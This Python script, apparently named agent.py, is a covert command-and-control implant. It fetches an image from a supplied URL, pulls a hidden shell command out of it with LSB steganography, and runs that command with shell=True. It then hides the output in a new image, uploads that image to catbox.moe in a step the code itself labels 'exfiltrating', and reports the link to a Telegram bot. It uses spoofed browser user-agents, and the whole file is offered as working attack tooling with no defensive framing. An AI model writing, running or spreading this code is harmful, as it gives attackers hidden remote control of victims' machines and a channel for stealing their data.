import os
import subprocess
import sys
from uuid import uuid4

import requests
from dotenv import load_dotenv
from PIL.Image import Image
from stegano import lsb

def download_image(url: str,
                   save_path: str):
    print(f"Downloading Command from: {url}")
    try:
        headers = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
        response: requests.Response = requests.get(url, headers=headers, allow_redirects=True)
        if response.status_code == 200:
            with open(save_path, 'wb') as f:
                f.write(response.content)
            return True
        return False
    except Exception as e:
        print(f"Download Error: {e}")
        return False

def upload_response(image_path: str,
                    upload_url: str):
    print("Exfiltrating result to Catbox...")
    headers: dict[str, str] = {'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'}
    try:
        with open(image_path, 'rb') as f:
            data = {'reqtype': 'fileupload'}
            files = {'fileToUpload': f}
            response = requests.post(upload_url, data=data, files=files, headers=headers)
            return response.text.strip()
    except Exception as e:
        print(f"Upload Error: {e}")
        return None

def send_to_telegram(bot_token: str,
                     chat_id, message):
    telegram_url: str = f"https://api.telegram.org/bot{bot_token}/sendMessage"
    
    payload: dict[str, str] = {
        "chat_id": chat_id,
        "text": message
    }

    try:
        response: requests.Response = requests.post(telegram_url, data=payload, timeout=20)
        if response.status_code == 200:
            print("Sent to Telegram successfully.")
        else:
            print(f"Telegram Error: {response.text}")
    except Exception as e:
        print(f"Telegram Exception: {e}")

def process_mission(image_path: str,
                    upload_url: str,
                    bot_token: str,
                    chat_id: str):
    try:
        # 1. Reveal Command
        command: str = lsb.reveal(image_path)
        if not command:
            print("No command found.")
            return
        print(f"Command Recieved: {command}")
        
        # 2. Execute Command
        output: bytes = subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT)
        print(f"Result captured ({len(output)} bytes). Encoding response...")
        
        # 3. Encode Result
        output_str: str = output.decode('utf-8')[:1000] 
        secret: Image = lsb.hide(image_path, "Result: " + output_str)
        response_filename: str = "response.png"
        secret.save(response_filename)
        
        # 4. Upload Response
        result_url = upload_response(response_filename, upload_url)
        
        if result_url:
            send_to_telegram(
                bot_token=bot_token,
                chat_id=chat_id,
                message=f"Result URL:\n{result_url}"
            )
            print("\n" + "="*50)
            print(f"Mission Complete. Response URL:\n{result_url}")
            print("="*50)
            
            # Clean up
            if os.path.exists(response_filename):
                os.remove(response_filename)

    except Exception as e:
        print(f"Error: {e}")

def main(command_url: str) -> None:
    CATBOX_API_URL: str = "https://catbox.moe/user/api.php"

    env_path: str = os.path.join(os.path.dirname(__file__), ".env")
    loaded: bool = load_dotenv(env_path)
    if not loaded:
        print(f"Environment file not found at: {env_path}")
        sys.exit(1)
    
    bot_token: str|None = os.environ.get("bot_token")
    if not bot_token:
        print("Bot token not found")
        sys.exit(1)
    
    chat_id: str|None = os.environ.get("chat_id")
    if not chat_id:
        print("Chat ID not found")
        sys.exit(1)

    temp_file: str = f"{uuid4().hex}.png"
    if download_image(command_url, temp_file):
        process_mission(temp_file, CATBOX_API_URL, bot_token, chat_id)
        if os.path.exists(temp_file):
            os.remove(temp_file)

if __name__ == "__main__":
    if len(sys.argv) < 2:
        print("Usage: python3 agent.py <COMMAND_URL>")
        sys.exit(1)

    url: str = sys.argv[1]
    main(url)
